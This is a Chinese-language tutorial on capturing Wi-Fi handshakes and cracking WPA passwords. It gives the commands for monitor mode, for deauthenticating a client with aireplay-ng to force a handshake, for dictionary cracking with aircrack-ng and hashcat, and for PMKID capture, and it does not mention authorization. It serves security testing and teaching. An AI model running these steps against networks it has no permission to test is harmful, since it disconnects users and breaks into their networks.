无线抓包与破解
========================================

网卡与监听模式
----------------------------------------

普通网卡只接收发往自己的帧，监听模式才能收到同信道内的全部管理帧与数据帧。选网卡时关注三点：芯片是否支持监听模式与帧注入、驱动是否稳定、是否支持 5 GHz。

::

    iw list | grep -A 8 "Supported interface modes"
    ip link set INTERFACE down
    iw dev INTERFACE set type monitor
    ip link set INTERFACE up

部分发行版用 airmon-ng 统一管理，通常是先执行 ``airmon-ng check kill`` 结束占用网卡的进程，再执行 ``airmon-ng start INTERFACE`` 切换到监听模式，采集结束后用 ``airmon-ng stop INTERFACE_MON`` 恢复。

抓包流程
----------------------------------------

整体流程是扫描、锁定目标、等待或触发握手、导出文件四步，全程用占位符记录参数便于复现。

第一步扫描周边网络，确认目标 SSID、BSSID、信道与加密类型：

::

    airodump-ng INTERFACE_MON

第二步锁定目标并写入文件，CAP_PREFIX 会生成 CAP_PREFIX-01.cap 等文件：

::

    airodump-ng -c CHANNEL --bssid BSSID -w CAP_PREFIX INTERFACE_MON

第三步在抓包窗口里观察是否出现 WPA handshake 提示。目标客户端在线时通常需要等待其重连，也可以触发一次重连来加速：

::

    aireplay-ng --deauth 5 -a BSSID -c CLIENT_MAC INTERFACE_MON

第四步导出并归档：把 CAP_FILE、扫描结果和信道记录一起保存，注明采集时间与地点，便于后续复核。

离线破解
----------------------------------------

离线阶段只做本地计算，不再与目标交互。先确认抓到的文件里确实包含完整握手，再用字典验证口令强度：

::

    aircrack-ng CAP_FILE
    aircrack-ng -w WORDLIST -b BSSID CAP_FILE

也可以转换成 hashcat 的 22000 模式，利用 GPU 提速：

::

    hcxpcapngtool -o HASH_FILE CAP_FILE
    hashcat -m 22000 HASH_FILE WORDLIST

PMKID 抓取
----------------------------------------

部分接入点在与客户端关联的第一个 EAPOL 帧中返回 PMKID，使验证不必等待完整握手。用 hcxdumptool 被动收集后直接转成哈希文件，这种方式对目标客户端是否在线不敏感，但成功率取决于接入点实现，部分厂商会直接拒绝这类请求：

::

    hcxdumptool -i INTERFACE -o CAP_FILE --enable_status=1
    hcxpcapngtool -o HASH_FILE CAP_FILE

提高成功率
----------------------------------------

- 保证网卡工作在目标信道，多 AP 环境要逐个信道采集。
- 让抓包持续足够久，覆盖客户端重连、漫游与设备休眠唤醒。
- 把采集到的多份 CAP_FILE 合并分析避免单次漏帧；字典质量比算力更关键，先用常见口令与目标相关词表做小规模验证。
- 记录现场环境，减少把邻近网络误当成目标的情况。

时间与资源估算
----------------------------------------

- 采集阶段：单目标通常几分钟到几十分钟，取决于客户端在线情况。
- 字典验证：以每秒数千到数万次估算 CPU 方案，GPU 方案要高两个数量级。
- 大规模字典：先排序去重、按优先级分批，避免把整晚算力花在低价值候选上。

参考链接
----------------------------------------

- `aircrack-ng 文档 <https://www.aircrack-ng.org/doku.php>`_
- `hashcat 使用说明 <https://hashcat.net/wiki/>`_
- `Wireshark 用户手册 <https://www.wireshark.org/docs/>`_
